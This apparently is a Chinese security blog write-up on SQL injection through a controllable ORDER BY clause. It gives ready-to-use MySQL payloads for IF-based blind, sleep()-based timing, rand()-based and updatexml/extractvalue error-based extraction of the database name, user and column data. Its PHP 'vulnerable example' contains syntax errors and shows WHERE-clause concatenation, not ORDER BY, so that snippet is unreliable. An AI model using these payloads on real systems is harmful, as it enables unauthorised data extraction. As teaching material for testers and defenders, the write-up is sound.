---
title: ORDER by 注入
seo_title: ORDER BY 参数中的 SQL 注入：条件判断、时间与报错
date: 2026-04-01 21:10:58
cover: /images/maodie.jpg
description: "分析 ORDER BY 参数可控时的 SQL 注入问题，整理基于 IF、时间、RAND 和报错的不同判断方式及实验示例。"
categories:
  - 漏洞研究
tags:
  - CTF-wp
---



## ORDER by 注入

如果order by 后面的字段可控，那么就可能造成order by注入

漏洞示例源码

```
$sql = 'select * from admin where username='".$username."'';
$result = mysql_query($sql);
$row = mysql_fetch_array($result);
if(isset($row)&&row['username']!="admin"){
	$hit="username error!";
}else{
	if ($row['password'] === $password){
		$hit="";
	}else{
		$hit="password error!";
	}
             
}
```

### 基于IF的盲注

```sql
order by if(1=1,id,username);
```

OR

```sql
order by if(表达式,1,(select id from information_schema.tables))
```

如果表达式为false时，sql语句会报ERROR 1242 (21000): Subquery returns more than 1 row的错误，导致查询内容为空，如果表达式为true是，则会返回正常的页面。

攻击示例：

```sql
order by if(left(version(),1)='5', 1, (select password from users));
order by if(ascii(substr(database(),1,1))>100, id, username);
```

### 基于时间的盲注

```sql
order by if(表达式,1,sleep(1))
```

延迟的时间并不是sleep(1)中的1秒，而是大于1秒。 它与所查询的数据的条数是成倍数关系的。

计算公式：**延迟时间=sleep(1)的秒数\*所查询数据条数**

如果查询的数据很多时，延迟的时间就会特别长

在写脚本时，可以添加timeout这一参数来避免延迟时间过长这一情况。

攻击示例：

```sql
order by if(ascii(substr((select target_column from target_table limit 0,1),1,1))=104, sleep(1), 1);
```

### 基于rand()的盲注

```
order by rand(表达式)
```

当表达式为true和false时，排序结果是不同的，所以就可以使用rand()函数进行盲注了。

攻击示例：

```
order by rand(ascii(substr(database(),1,1))>96);
```

### 报错注入

```
order by updatexml(1,if(1=2,1,(表达式)),1)
order by extractvalue(1,if(1=2,1,(表达式)));
```

因为`1=2`,所以执行表达式内容

例如`order by updatexml(1,if(1=2,1,concat(0x7e,database(),0x7e)),1)`获取数据库名

若改成`1=1`,则页面正常显示

攻击示例

```
order by updatexml(1, concat(0x7e, (select database()), 0x7e), 1);
order by extractvalue(1, concat(0x7e, (select user())));
```

